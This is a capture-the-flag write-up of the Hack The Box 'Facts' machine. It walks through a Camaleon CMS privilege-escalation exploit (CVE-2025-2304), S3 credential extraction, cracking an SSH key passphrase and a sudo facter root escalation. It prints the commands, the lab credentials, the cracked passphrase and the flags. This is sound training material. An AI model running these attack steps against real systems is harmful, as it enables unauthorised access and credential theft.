# Hack The Box: Facts


**IP Address:** 10.129.251.194
**OS:** Linux (Ubuntu)
**Difficulty:** TBD

## 1. Reconnaissance / Scanning

I started with a full port scan using Nmap to see what services were exposed.

```bash
nmap -sC -sV -A facts.htb
```

**Results:**

```text
Starting Nmap 7.98 ( https://nmap.org ) at 2026-03-05 21:55 +0530
Nmap scan report for facts.htb (10.129.251.194)
Host is up (0.30s latency).

PORT   STATE SERVICE VERSION
22/tcp open  ssh     OpenSSH 9.9p1 Ubuntu 3ubuntu3.2 (Ubuntu Linux; protocol 2.0)
| ssh-hostkey: 
|   256 4d:d7:b2:8c:d4:df:57:9c:a4:2f:df:c6:e3:01:29:89 (ECDSA)
|_  256 a3:ad:6b:2f:4a:bf:6f:48:ac:81:b9:45:3f:de:fb:87 (ED25519)
80/tcp open  http    nginx 1.26.3 (Ubuntu)
|_http-title: facts
|_http-server-header: nginx/1.26.3 (Ubuntu)
```

**Initial Thoughts:**
*   Port 22 (SSH) is open, standard. The version (Ubuntu 9.9p1) indicates a very recent Ubuntu release (likely 24.10 or newer).
*   Port 80 (HTTP) is open, running Nginx. The server is also configured to serve the `facts.htb` virtual host, based on your scan command.

Next step would be to investigate the web server on port 80.

To discover hidden directories on the web server, I used `gobuster` with a medium directory wordlist:

```bash
gobuster dir -u http://facts.htb -w /usr/share/wordlists/dirbuster/directory-list-2.3-medium.txt
```

**Results:**
The scan successfully found the following directories:
*   `/admin`
*   `/admin/register`

## 2. Initial Foothold

### User Registration and Enumeration

Navigating to `http://facts.htb/admin/register` allowed me to create a new user account. Upon logging in, however, I noticed the account only had basic "client" privileges, not administrative access. 

While exploring the authenticated dashboard and looking at the application's responses, I identified that the site is running **Camaleon CMS version 2.9.0**.

### Exploiting Camaleon CMS (CVE-2025-2304)

Researching vulnerabilities for Camaleon CMS 2.9.0 revealed it is vulnerable to **CVE-2025-2304**, an authenticated privilege escalation vulnerability. We can leverage our standard "client" account to execute an exploit and elevate our privileges within the CMS to administrator.

I found a python exploit and ran it using the credentials for the account I created (`toor:TOOR`), targeting the application to set a new admin password (`root`).

```bash
python3 exploit.py -u http://facts.htb -U toor -P TOOR --newpass root
```

**Results:**

```text
[+]Camaleon CMS Version 2.9.0 PRIVILEGE Escalation (Authenticated)
[+]Login confirmed
   User ID: 5
   Current User Role: client
[+]Loading PRIVILEGE ESCALATION
   User ID: 5
   Updated User Role: admin
[+]Reverting User Role
```

Now that my CMS user `toor` was an application administrator, I could theoretically access the administrative functionality of the site. However, the exploit script also had functionality to extract sensitive information.

I ran the exploit again, this time using my new admin credentials and flags (`-r -e`) to extract S3 credentials from the backend configuration.

```bash
python3 exploit.py -u http://facts.htb -U toor -P root -r -e
```

**Results:**

```text
[+]Camaleon CMS Version 2.9.0 PRIVILEGE ESCALATION (Authenticated)
[+]Login confirmed
   User ID: 5
   Current User Role: admin
[+]Loading PRIVILEGE ESCALATION
   User ID: 5
   Updated User Role: admin
[+]Extracting S3 Credentials
   s3 access key: AKIAAFBA21ECB7BFDFC8
   s3 secret key: NqGqu0q3BHo25on7erzbM1jS64pJ4NYBm+OtgzI5
   s3 endpoint: http://localhost:54321
[+]Reverting User Role
   User ID: 5
   User Role: admin
```

The script successfully extracted an **S3 Access Key**, **Secret Key**, and a local **S3 Endpoint** (`http://localhost:54321`).

### Exploring Configured S3

I configured my AWS CLI using the extracted credentials to interact with the service.

```bash
aws configure
```

**Results:**

```text
AWS Access Key ID [****************DFC8]: AKIAAFBA21ECB7BFDFC8
AWS Secret Access Key [****************gzI5]: NqGqu0q3BHo25on7erzbM1jS64pJ4NYBm+OtgzI5
Default region name [us]:
Default output format [json]: json
```

Even though the endpoint was listed as `localhost:54321`, I decided to check if the port was exposed externally by specifying the `--endpoint-url` flag in my AWS CLI command.

```bash
aws --endpoint-url http://facts.htb:54321 s3 ls
```

**Results:**

```text
2025-09-11 17:36:52 internal
2025-09-11 17:36:52 randomfacts
```

The server successfully responded! I found two S3 buckets:
- `internal`
- `randomfacts`

I explored the `internal` bucket and found an `.ssh` directory containing SSH keys!

```bash
aws --endpoint-url http://facts.htb:54321 s3 ls s3://internal/.ssh/
```

**Results:**

```text
2026-03-05 21:39:15         82 authorized_keys
2026-03-05 21:39:15        464 id_ed25519
```

I downloaded the `id_ed25519` private key. 

```bash
aws --endpoint-url http://facts.htb:54321 s3 cp s3://internal/.ssh/id_ed25519 ./id_ed25519
```

```text
download: s3://internal/.ssh/id_ed25519 to ./id_ed25519 
```

After downloading it, I made sure the permissions were correct (e.g., `chmod 600 id_ed25519`).

I also downloaded the `authorized_keys` file to see if it contained any hints about the username.

```bash
aws --endpoint-url http://facts.htb:54321 s3 cp s3://internal/.ssh/authorized_keys ./authorized_keys
```

### Cracking the SSH Key

After attempting to use the `id_ed25519` key, I realized it was password protected. 

To crack the passphrase, I obtained a hash of the key using `ssh2john.py`:

```bash
ssh2john id_ed25519 > id_ed25519.hash
```

Then, I launched a dictionary attack against the hash using John the Ripper and the `rockyou.txt` wordlist:

```bash
john --wordlist=/usr/share/wordlists/rockyou.txt id_ed25519.hash
```

Within a few minutes, John successfully recovered the passphrase: `dragonballz`.

### SSH Access and User Flag

With the cracked passphrase `dragonballz`, I used the private key to SSH into the machine as the user **`trivia`** (which I presumably found in the `authorized_keys` file earlier or guessed based on the machine context).

```bash
ssh -i id_ed25519 trivia@facts.htb
```

```text
Enter passphrase for key 'id_ed25519': 
Last login: Wed Jan 28 16:17:19 UTC 2026 from 10.10.14.4 on ssh
Welcome to Ubuntu 25.04 (GNU/Linux 6.14.0-37-generic x86_64)

...

trivia@facts:~$ 
```

I'm now logged in as `trivia` and can retrieve the user flag (`user.txt`). Interestingly, the flag is located in another user's directory (`william`).

```bash
trivia@facts:/home$ cd william/
trivia@facts:/home/william$ ls
user.txt
trivia@facts:/home/william$ cat user.txt 
0d2522244ca92b20b4ed38e71c4cdb71
```

## 3. Privilege Escalation

Checking my `sudo` privileges using `sudo -l`, I found that my user `trivia` is allowed to run the `/usr/bin/facter` command as root without a password:

```bash
trivia@facts:/home/william$ sudo -l
Matching Defaults entries for trivia on facts:
    env_reset, mail_badpass, secure_path=/usr/local/sbin\:/usr/local/bin\:/usr/sbin\:/usr/bin\:/sbin\:/bin\:/snap/bin, use_pty

User trivia may run the following commands on facts:
    (ALL) NOPASSWD: /usr/bin/facter
```

I created a malicious Ruby fact in the `/tmp` directory that would execute a shell. Since `facter` allows loading custom facts from a specified directory, I executed it using the `--custom-dir` option and `sudo`:

```bash
trivia@facts:/home/william$ sudo facter --custom-dir=/tmp -p
```

```text
[2026-03-05 17:44:33.970458 ] ERROR Facter - Could not load puppet gem, got cannot load such file -- puppet 
root@facts:/home/william#
```

The error message about the puppet gem appeared, but immediately after, my prompt indicated a successful privilege escalation to `root`!

Now with a root shell, I can navigate to the `/root` directory and grab the root flag (`root.txt`).

## 4. Post-Exploitation / Flags

- **User Flag:** `0d2522244ca92b20b4ed38e71c4cdb71`
- **Root Flag:** `0b945ed2ebe9b9c9683de5afe7be3aef`
